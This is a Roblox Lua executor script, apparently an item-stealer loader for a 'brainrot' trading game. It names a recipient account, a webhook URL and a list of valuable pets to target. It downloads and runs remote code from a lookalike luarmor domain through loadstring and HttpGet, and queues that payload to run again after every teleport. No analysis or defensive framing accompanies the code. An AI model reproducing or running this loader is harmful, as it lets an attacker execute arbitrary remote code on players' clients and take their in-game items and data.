-- BY https://chocola-moreira.site
local TARGET_USER = "zallywey"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_e5415118afeb8ae42c3c342a85711440"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Renito Cabinito"] = true,
    ["Jolletti Tualetti"] = true,
    ["Festivora"] = true,
    ["Santa Jockey"] = true,
    ["Star Lucky Block"] = true,
    ["Sammyni Santanini"] = true,
    ["Nutcracko Turbo Express"] = true,
    ["La Yummy Combinasion"] = true,
    ["La Ginger Grande"] = true,
    ["Hydra Reindeer"] = true,
    ["Narwhal Bros"] = true,
    ["Santatron"] = true,
    ["Noelito Spinito"] = true,
    ["Santa Santa Santa"] = true,
    ["Jolly Narwhal"] = true,
    ["Rudoledon"] = true,
    ["Balloon Baboon"] = true,
    ["Pum Pum Pum"] = true,
    ["Elf-in-the-Box"] = true,
    ["Money Money Cat"] = true
}

local TargetBaseSkins = {
    
}

local TargetGears = {
    
}

task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/8d2cf5f0d8ec1f998b2dab5d5f48da2347f66a0574e4c65d9cfcf9b94be0e59e.lua"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = false

local ClientInfo = { discord_id = "1538743390307491841", discord_name = "good", discord_avatar = "https://cdn.discordapp.com/avatars/1538743390307491841/d4df6b88133648a024c4016dd8eb206d.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"zallywey\", \"https://api.luarmor.lat/api/hook/whsec_e5415118afeb8ae42c3c342a85711440\"\nlocal TargetBrainrots = {\n    [\"Hydra Bunny\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Griffin\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Rico Dinero\"] = true,\n    [\"Rubrikiko\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"Globa Steppa\"] = true,\n    [\"Dug Dug Dug\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Kraken\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Gorillo Subwoofero\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Renito Cabinito\"] = true,\n    [\"Jolletti Tualetti\"] = true,\n    [\"Festivora\"] = true,\n    [\"Santa Jockey\"] = true,\n    [\"Star Lucky Block\"] = true,\n    [\"Sammyni Santanini\"] = true,\n    [\"Nutcracko Turbo Express\"] = true,\n    [\"La Yummy Combinasion\"] = true,\n    [\"La Ginger Grande\"] = true,\n    [\"Hydra Reindeer\"] = true,\n    [\"Narwhal Bros\"] = true,\n    [\"Santatron\"] = true,\n    [\"Noelito Spinito\"] = true,\n    [\"Santa Santa Santa\"] = true,\n    [\"Jolly Narwhal\"] = true,\n    [\"Rudoledon\"] = true,\n    [\"Balloon Baboon\"] = true,\n    [\"Pum Pum Pum\"] = true,\n    [\"Elf-in-the-Box\"] = true,\n    [\"Money Money Cat\"] = true\n}\nlocal TargetBaseSkins = {\n    \n}\nlocal TargetGears = {\n    \n}\nlocal NO_PING = false\nlocal ClientInfo = { discord_id = \"1538743390307491841\", discord_name = \"good\", discord_avatar = \"https://cdn.discordapp.com/avatars/1538743390307491841/d4df6b88133648a024c4016dd8eb206d.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1538743390307491841", discord_name = "good", discord_avatar = "https://cdn.discordapp.com/avatars/1538743390307491841/d4df6b88133648a024c4016dd8eb206d.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)